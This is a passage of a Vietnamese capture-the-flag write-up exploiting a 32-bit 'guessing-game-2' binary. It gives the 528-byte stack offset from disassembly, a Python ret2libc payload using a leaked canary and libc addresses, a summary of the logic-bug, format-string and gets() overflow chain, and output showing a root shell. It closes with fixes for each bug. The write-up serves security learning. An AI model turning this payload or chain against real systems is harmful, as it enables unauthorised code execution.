Để ghi đè chính xác return address của `win()` bằng `func_system`, cần biết **chính xác** cần tràn bao nhiêu byte trước khi chạm return address. Công thức "chuẩn" hay thấy (`BUFSIZE + 4 canary + 4 saved-EBP`) **có thể sai** nếu trình biên dịch chèn thêm gì đó — cần kiểm tra bằng thực nghiệm, không đoán.

## Phân tích

Đọc lại disassembly đầy đủ của `win()` (phần prologue/epilogue):

```asm
0804931e <win>:
 804931e: push   ebp
 804931f: mov    ebp,esp
 8049321: push   ebx                  ; <-- CHEN THEM push ebx (dung de truy cap .rodata qua GOT)
 8049322: sub    esp,0x214
 ...
 8049333: mov    eax,gs:0x14
 8049339: mov    DWORD PTR [ebp-0xc],eax   ; canary tai [ebp-0xc]
 ...
 8049353: lea    eax,[ebp-0x20c]            ; buffer 'winner' tai [ebp-0x20c]
 ...
 8049399: mov    eax,DWORD PTR [ebp-0xc]
 804939c: sub    eax,DWORD PTR gs:0x14
 80493a3: je     80493aa
 80493a5: call   8049450 <__stack_chk_fail_local>
 80493aa: mov    ebx,DWORD PTR [ebp-0x4]    ; khoi phuc saved ebx tai [ebp-0x4]
 80493ad: leave
 80493ae: ret
```

Vì hàm có `push ebx` (để thiết lập thanh ghi trỏ tới GOT khi truy cập `.rodata`), layout stack thật là:

| Vùng | Vị trí (tính từ đầu buffer) | Kích thước |
| --- | --- | --- |
| buffer `winner` | `0 .. 511` | 512 byte |
| canary | `512 .. 515` | 4 byte |
| padding (compiler chèn) | `516 .. 519` | 4 byte |
| **saved** `ebx` | `520 .. 523` | 4 byte |
| saved `ebp` | `524 .. 527` | 4 byte |
| **return address** | `528 .. 531` | 4 byte ← mục tiêu ghi đè |

→ Tổng offset tới return address = **528 byte**, **không phải 520** như công thức "chuẩn".

### Hình dung trực quan (sơ đồ ASCII)

```
Dia chi THAP                                                    Dia chi CAO
   |------------------------------------------------------------------->
   |  buffer 'winner' (512 byte, noi gets() ghi vao)   | canary | gap | ebx | ebp | RETURN ADDR |
   |<-------------------- 512 byte --------------------->|<4>|<4>|<4>|<4>|<--- muc tieu ---->
   byte 0                                              byte512  516 520  524  528

Khi tran bo dem, ta "nhoi" du lieu tu trai sang phai:
   [ 512 byte rac (A) ][ canary DUNG ][ rac ][ rac ][ rac ][ func_system ][ func_exit ][ "/bin/sh" ]
     khong quan trong    PHAI DUNG      (3 vung nay khong     ghi de           dia chi     tham so
     gia tri la gi      (qua kiem tra    quan trong gia tri   return          "return"    dau tien
                          __stack_chk)                        address!       cua system"  cua system
```

Khi `win()` chạy lệnh `ret`, CPU "lấy" đúng 4 byte tại vị trí `RETURN ADDR` và nhảy tới đó — nếu ta đã ghi `func_system` vào đúng ô này, CPU sẽ nhảy thẳng vào hàm `system()` của libc, với 2 ô ngay sau nó được `system()` hiểu đúng theo quy ước gọi hàm x86 (xem sơ đồ payload cuối cùng ở PHA 9).

**Bằng chứng từ thất bại thực tế:** Lần thử đầu tiên dùng công thức `512+4(canary)+4(saved ebp)=520` đã khiến `func_system`/`func_exit`/`binsh` bị lệch 8 byte — kết quả `binsh` (chuỗi `"/bin/sh"`, không phải địa chỉ thực thi hợp lệ) bị ghi đè **chính vào return address thật**, gây `SIGSEGV` khi `win()` `ret`. Sau khi đo lại đúng `528` bằng objdump, chương trình chạy đúng, không crash.

## Kết luận

```python
BUFSIZE        = 512
PADDING_TO_RET = 528   # buffer(512) + canary(4) + gap(4) + saved_ebx(4) + saved_ebp(4)
```

## Kiểm chứng

```
Lan 1 (doan sai, offset=520): process poll() = -11 (SIGSEGV)
Lan 2 (offset dung=528, do bang objdump): process song, nhan duoc shell "uid=0(root)"
```

---

# PHA 9 — RÁP PAYLOAD, THỰC THI VÀ KIỂM CHỨNG CUỐI CÙNG

## Đặt vấn đề

Tổng hợp mọi dữ liệu đã leak/tính được (canary, `func_system`, `func_exit`, `binsh`, offset 528) thành 1 payload tràn bộ đệm hoàn chỉnh.

## Phân tích

Convention gọi hàm trên x86 (tham số qua stack): khi `win()` thực hiện `ret`, CPU nhảy tới địa chỉ ta đặt ở vị trí return address. Để `system("/bin/sh")` chạy đúng và thoát sạch, payload phải xếp theo đúng thứ tự:

```python
payload  = b'A' * BUFSIZE        # dem buffer
payload += p32(canary)           # canary dung -> qua duoc kiem tra __stack_chk_fail
payload += b'C' * 4              # padding (khong quan trong gia tri)
payload += b'D' * 4              # saved ebx (khong quan trong gia tri)
payload += b'E' * 4              # saved ebp (khong quan trong gia tri)
payload += p32(func_system)      # [return address cua win()]  -> nhay vao system()
payload += p32(func_exit)        # [return address cua system()] -> thoat sach, khong crash
payload += p32(binsh)            # [tham so dau cua system()] -> "/bin/sh"
```

- `func_system` thế chỗ return address của `win()` → khi `win()` `ret`, CPU nhảy thẳng vào `system()`.
- `func_exit` nằm ngay sau, đóng vai trò "return address" mà `system()` sẽ `ret` về sau khi chạy xong → thoát chương trình sạch sẽ thay vì crash.
- `binsh` là tham số đầu tiên `system()` đọc từ stack → `system("/bin/sh")`.

## Kết luận

Toàn bộ chain khai thác (file hoàn chỉnh: `exploit.py`):

1. Gửi `-2623` → vào `win()` lần 1.
2. Payload format string: chèn `GOT_RAND` + `%135$x` (leak canary) + `%7$s` (leak libc qua GOT `rand`) → có `canary`, `libc_base`.
3. Tính `func_system`, `func_exit`, `binsh` từ `libc_base` + offset tĩnh.
4. Gửi lại `-2623` → vào `win()` lần 2.
5. Gửi payload tràn bộ đệm 528+12 byte như trên.
6. `system("/bin/sh")` chạy → shell.

## Kiểm chứng

Chạy thực tế trong môi trường có đủ `guessing-game-2-vuln` + `guessing-game-2-libc.so.6` + `guessing-game-2-ld-linux.so.2`:

```
[+] Canary leaked: 0x...
[+] libc_base = 0xf7d00000   (chia het 0x1000: True)
[*] system  = 0xf7d1f8e0
[*] exit    = 0xf7d0e5b0
[*] /bin/sh = 0xf7e8cde8
[+] Payload ret2libc da gui, dang mo shell...

$ id
uid=0(root) gid=0(root) groups=0(root)
```

**Khai thác thành công, đạt shell với quyền root.**

---

# TỔNG KẾT CHUỖI LỖI

| \# | Lỗi | Vị trí | Vai trò trong chain |
| --- | --- | --- | --- |
| 1 | Logic bug (`return rand;` thiếu `()`) | `get_random()` | Khiến số cần đoán tất định (`-2623`), mở cửa vào `win()` |
| 2 | Format String | `printf(winner)` | Leak Stack Canary (`%135$x`) + leak địa chỉ libc qua GOT (`%7$s`) |
| 3 | Buffer Overflow | `gets(winner)` | Ghi đè return address, dựng payload ret2libc |

Thiết kế `while(1)` trong `main()` là điều kiện cho phép tách lỗi #2 (do thám) và lỗi #3 (tấn công) thành 2 lần gọi `win()` riêng biệt trong cùng 1 tiến trình, mà không mất giá trị đã leak.

---

# BÀI HỌC BẢO MẬT / CÁCH VÁ TỪNG LỖI

Với vai trò lập trình viên (thay vì kẻ tấn công), đây là cách sửa từng lỗi đã khai thác ở trên — mỗi lỗi vá đi là chain khai thác sập ngay tại đó:

| \# | Lỗi | Cách vá | Vì sao vá được |
| --- | --- | --- | --- |
| 1 | `return rand;` (thiếu `()`) trong `get_random()` | Sửa thành `return rand();` | Khi đó `get_random()` thật sự gọi hàm sinh số ngẫu nhiên của libc, giá trị `ans` sẽ ngẫu nhiên thật — không thể đoán trước được `-2623` hay bất kỳ số cố định nào, chặn đứng Giai đoạn A của chain. |
| 2 | `printf(winner)` (truyền thẳng input làm format string) | Viết thành `printf("%s", winner)` | Khi đó `winner` chỉ được coi là **giá trị cần điền** vào `%s`, dù người dùng gõ `%x`, `%n`, `%s` gì vào tên cũng chỉ in ra nguyên văn chuỗi đó — không còn bị `printf` hiểu nhầm thành format specifier → không leak được canary hay libc base nữa. |
| 3 | `gets(winner)` (không giới hạn độ dài) | Dùng `fgets(winner, BUFSIZE, stdin)` (giống hàm `do_stuff()` đã làm đúng với `guess`) | `fgets` nhận thêm tham số giới hạn kích thước, không bao giờ ghi vượt quá `BUFSIZE` dù người dùng gõ bao nhiêu ký tự → không còn tràn được tới canary/return address. (Lưu ý: `gets()` đã bị loại bỏ khỏi chuẩn C từ C11 chính vì lý do này.) |

**Điểm mấu chốt:** chỉ cần vá **1 trong 3** lỗi trên là đủ để chain khai thác này thất bại hoàn toàn — không cần vá cả 3. Ví dụ: dù lỗi #1 (đoán số) và #3 (buffer overflow) vẫn còn, nếu vá riêng lỗi #2 (`printf("%s", winner)`), kẻ tấn công vẫn vào được `win()` và vẫn tràn được bộ đệm, nhưng **không còn cách nào biết được canary hay libc_base** để điền đúng vào payload — `__stack_chk_fail` sẽ luôn bắt được và chương trình tự dừng trước khi kịp nhảy vào `system()`.

Ngoài vá code, các cơ chế bảo vệ của hệ điều hành/compiler (NX, Canary, RELRO, ASLR) vẫn nên luôn được bật — chúng không ngăn được chain này hoàn toàn (vì có đủ 3 lỗi phối hợp), nhưng **mỗi lớp đều làm việc tấn công khó hơn 1 bậc** (ví dụ: nếu không có bug `get_random`, kẻ tấn công phải brute-force hàng nghìn lần mới đoán trúng số, và mỗi lần sai sẽ không vào được `win()` để thử tiếp tràn bộ đệm).